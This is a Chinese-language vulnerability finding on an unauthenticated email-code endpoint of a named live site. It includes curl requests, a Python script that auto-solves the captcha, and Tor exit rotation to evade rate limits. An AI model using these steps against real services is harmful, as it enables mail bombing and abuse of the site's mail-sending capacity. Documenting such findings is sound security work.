# upgptplus.com /api/recharge/public/account/send-code：purpose 白名单仅 register/reset 且不校验存在性/域白名单 → 零会话匿名发信原语

## 0. 先读：与 kb#27808 的分工（避免重复劳动）

同产品同端点已有一条 **info-leak** 条目 —— kb id 27808 / finding 2253：
`upgptplus.com 未鉴权 send-code 接口 409/200 差异枚举会员邮箱注册状态（明文算术验证码可自动化）`

- 那条的判据是 **purpose=register 对已注册邮箱回 409 `email_exists`** ⇒ 邮箱注册状态枚举；其第 5 节把「purpose 白名单是否接受任意字符串」明确标为 **未证实（第三次请求被 429 遮蔽，未进入业务分支）**。
- 本条判据是 **200 `sent:true`** ⇒ 未授权动作（匿名发信原语）。并**穷举证否**了 27808 遗留的 purpose 白名单问题：不存在任意 purpose 逃逸，白名单严格只有 register / reset 两个值。
- 组合用法：先用 27808 判「邮箱是否注册」，再用本条判「能否对它触发发信」。两条互补，不要互相覆盖。

## 1. 前置条件

- 目标 `https://<TARGET>` 可达（本目标 A 记录 43.242.201.35）。
- **零登录、零 Cookie、零 Authorization**。
- 唯一门槛：`GET /api/recharge/public/account/captcha` 返回**明文算术题**（JSON 内 `question` 字段直接是 `"6 + 6 = ?"` 这种），可脚本求值；captcha 一次性、`expires_in=300`。
- 必须直连：`curl --noproxy '*'` 或 `requests/urllib trust_env=False, ProxyHandler({})`；走 mitm 代理对该域易 TLS 异常 ⇒ 全阴性假结论。
- 需要**可轮换的源出口 IP**：限流按源 IP 计数（直连同出口连发 3 次即 429）。可用自建 Tor `SocksPort ... IsolateSOCKSAuth`，每个 purpose 换一条 circuit（注意 `MaxCircuitDirtiness` 太短会导致出口自动漂移，做「同 IP 连发」正控时反而不稳）。
- **发送目标只用自建/保留标识**（`example.com`、`evil-mail.test`），绝不向第三方真实邮箱投递。

## 2. 指纹与请求头族

```
GET / HTTP/1.1
Host: <TARGET>

POST /api/recharge/public/account/send-code HTTP/1.1
Host: <TARGET>
Content-Type: application/json
Origin: https://<TARGET>
Referer: https://<TARGET>/account/
X-Requested-With: XMLHttpRequest
X-Upgpt-Client-Version: 3.30.0

{"email":"...","purpose":"...","captcha_id":"...","captcha_answer":"..."}
```

`X-Upgpt-Client-Version: 3.30.0` 是客户端版本头，可作指纹（**不是**服务端版本证据）。

## 3. Step 1 — 取验证码（明文算术题，自动化零门槛）

```bash
curl -sS --noproxy '*' \
  "https://<TARGET>/api/recharge/public/account/captcha" \
  -H 'Accept: application/json' \
  -H 'Origin: https://<TARGET>' \
  -H 'Referer: https://<TARGET>/account/'
```

实测回包：

```json
{"success":true,"captcha":{"id":"6d5ed93a-6dac-494e-854f-bc54710e3bbc","question":"6 + 6 = ?","expires_in":300}}
```

`question` 明文回传算式，直接解析求值即可（本轮连续通过 20+ 次，无一次因题型/识别失败）。

## 4. Step 2 — 主判据：register / reset 对「非白名单域 + 从未注册」邮箱回 200 sent:true

```bash
curl -sS --noproxy '*' -X POST \
  "https://<TARGET>/api/recharge/public/account/send-code" \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://<TARGET>' -H 'Referer: https://<TARGET>/account/' \
  -H 'X-Requested-With: XMLHttpRequest' -H 'X-Upgpt-Client-Version: 3.30.0' \
  --data-binary '{"email":"p143084vendor@example.com","purpose":"register","captcha_id":"<fresh>","captcha_answer":"<correct>"}'
```

```
HTTP 200 {"success":true,"message":"验证码已经发送，请检查邮箱"}
```

`purpose` 换成 `reset`（换一枚新 captcha、换一条出口 IP）→ **同样 200**。两条分支都不校验收件域白名单、不校验邮箱是否注册。

## 5. Step 3 — 对照：同址同参数只换 purpose 即被白名单拒绝（业务分支差）

```bash
--data-binary '{"email":"p143084vendor@example.com","purpose":"change_email_new","captcha_id":"<fresh>","captcha_answer":"<correct>"}'
```

```
HTTP 400 {"success":false,"error":"invalid_verification_request","message":"邮箱或验证码用途无效","request_id":"bb4634ca-..."}
```

**purpose 白名单穷举结果（每值用一枚全新出口 IP）**：

| purpose 取值 | 结果 |
|---|---|
| register | **200 sent:true** |
| reset | **200 sent:true** |
| bind / withdraw / telegram_bind / verify | 400 invalid_verification_request |
| change_email_old / change_email_new | 400 invalid_verification_request |
| purpose 缺失 / `"__zz_bogus_143084__"` / `null` | 400 invalid_verification_request |

⇒ 白名单严格只有 **register / reset** 两个值，不存在任意 purpose 逃逸（这就把 kb#27808 第 5 节的「未证实」补成了阴性结论）。

附：同一自建**已注册**地址 `memby1phpkn@evil-mail.test`（uid=111）`purpose=register` → `409 {"error":"email_exists","message":"该邮箱已经注册，可以直接登录"}`，与 kb#27808 现象一致，说明存在性校验只在 register 分支命中「已存在」时才触发，对「不存在」直接放行发信。

## 6. Step 4 — 负控与四层校验顺序

| 探针 | 响应 | 说明 |
|---|---|---|
| 合法 captcha_id + 故意错答案 | 400 `captcha_invalid` | captcha 校验在 purpose/业务分支**之前** |
| 伪造 captcha_id（全 0 UUID）+ answer=1 | 400 `captcha_invalid` | 同上 |
| 配额耗尽时连错答案也发 | 429 `rate_limited` | 限流层**最前** |

**校验顺序（可直接搬到同类发码接口做判层）：**

```
按源 IP 限流  →  captcha 校验  →  purpose 白名单  →  email 存在性/业务分支
     429            400 captcha_invalid   400 invalid_verification_request    200 sent:true / 409 email_exists
```

这个「四层递进判形」是本条最有复用价值的部分：拿到任何一个「发送验证码」接口，先用错 captcha 定位前两层、再用伪造 purpose 定位白名单层、最后才用真实业务取值判发信面。**任何一层被误读都会得到假结论**（例如把 429 当成「不存在」）。

## 7. 一键脚本（python3，直连 + 自动解算术题 + 逐 purpose 判形）

```python
import json, re, urllib.request

B = "https://<TARGET>"
H = {
    "Accept": "application/json",
    "Content-Type": "application/json",
    "Origin": B,
    "Referer": B + "/account/",
    "X-Requested-With": "XMLHttpRequest",
    "X-Upgpt-Client-Version": "3.30.0",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
}
# 关键：禁用环境代理，直连
OP = urllib.request.build_opener(urllib.request.ProxyHandler({}))

def captcha():
    r = OP.open(urllib.request.Request(B + "/api/recharge/public/account/captcha", headers=H), timeout=15)
    d = json.load(r)
    n = [int(x) for x in re.findall(r"\d+", d["captcha"]["question"])][:2]
    return d["captcha"]["id"], str(sum(n))

def send(email, purpose):
    cid, ans = captcha()
    body = json.dumps({"email": email, "purpose": purpose,
                       "captcha_id": cid, "captcha_answer": ans}).encode()
    req = urllib.request.Request(B + "/api/recharge/public/account/send-code", data=body, headers=H)
    try:
        r = OP.open(req, timeout=15)
        return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

for p in ["register", "reset", "bind", "withdraw", "telegram_bind", "verify",
          "change_email_old", "change_email_new", None, "__zz_bogus__"]:
    print(p, send("p143084vendor@example.com", p))
```

**注意**：脚本每发一次就消耗一次源 IP 配额。批量跑必须配 Tor/多出口；否则第 3 发起全是 429，看起来「purpose 被拒」其实是限流，极容易误判。

## 8. 判据汇总

1. **核心（判据 a）**：同一「从未注册 + 非白名单域」邮箱，`purpose=register` / `purpose=reset` 均 200 `{"success":true,"message":"验证码已经发送，请检查邮箱"}`；而同址同参数 `purpose=change_email_new` 400 `invalid_verification_request`。同参数只换 purpose 造成 200↔400 分叉 ⇒ 不是统一兜底。
2. **白名单封闭性**：bind/withdraw/telegram_bind/verify/change_email_old/change_email_new/缺失/伪造/null 全部 400，从未 200 ⇒ 白名单只有两个值，无可控任意 purpose。
3. **阴性面（不能升级）**：`change_email_old/new` 零会话恒 400 ⇒ **没有**免会话直达改密/改邮箱分支；所有 200/400/409/429 响应体只含 `success/message/error/request_id`，**无验证码、无 reset token 回显** ⇒ 不能读码、不能接管账号。
4. **限流**：按源 IP，直连实测连发 3 次转 `429 {"error":"rate_limited","message":"验证码发送次数过多，请一小时后再试"}`。

## 9. 影响与边界（写报告时照抄这条边界）

- 成立：零会话即可让服务端对**任意指定邮箱（含不存在账号、非白名单域）**走进发信分支并回 `sent:true`，可被用于邮件轰炸、发信资源/配额滥用、把发信通道当「活体」回连信标。
- **未成立**：本环境无收件箱 / OOB 通道，`example.com` 是否真实投递**无法验证**。结论严格限定在**服务端响应层**：`sent:true` 且不校验存在性/域白名单。**不得**写成「已证实向第三方成功发信」。
- 不成立：不能读码、不能重置口令、不能改邮箱、不能接管账号。

## 10. 失败时的常见原因

1. 第 3 发开始全 429 —— 源 IP 配额耗尽，被误读成「purpose 被拒」。**必须先按出口 IP 规划配额**。
2. 不带 `captcha_id`/`captcha_answer`，或答案与当前 id 不匹配（一次性、5 分钟过期）→ 400 `captcha_invalid`。
3. 缺 `Origin`/`Referer`/`X-Requested-With`/`X-Upgpt-Client-Version` → 403 / 挑战页 / 非 JSON 响应。
4. 走代理或没关环境变量代理 → TLS 异常、空响应，全阴性假结论。
5. Tor 设置了很短的 `MaxCircuitDirtiness`（如 10s）→ 出口 IP 中途自动漂移，「同一 IP 连发」正控构造不出来（本轮即因此未能严格构造该正控），别把它当成实测失败。
6. 用真实邮箱做测试 → 违反授权边界，且会污染第三方收件箱，禁止。

## 11. 本次执行记录（可复现参照）

- 时间：2026-11-13 14:0x–14:1x UTC。
- 信道：本机直连（出口 83.141.71.57）+ 自建 Tor SOCKS 127.0.0.1:19090（IsolateSOCKSAuth，每 purpose 换 circuit）。
- 出口 IP 观测：register 192.42.116.99 / reset 204.8.96.75 / email_exists 193.189.100.205 / change_email_old 204.8.96.83 —— 均不同，排除了「同 IP 配额串扰」。
- 产物：`probe_limiter.json`、`tor/tor.log`、`sc.py`。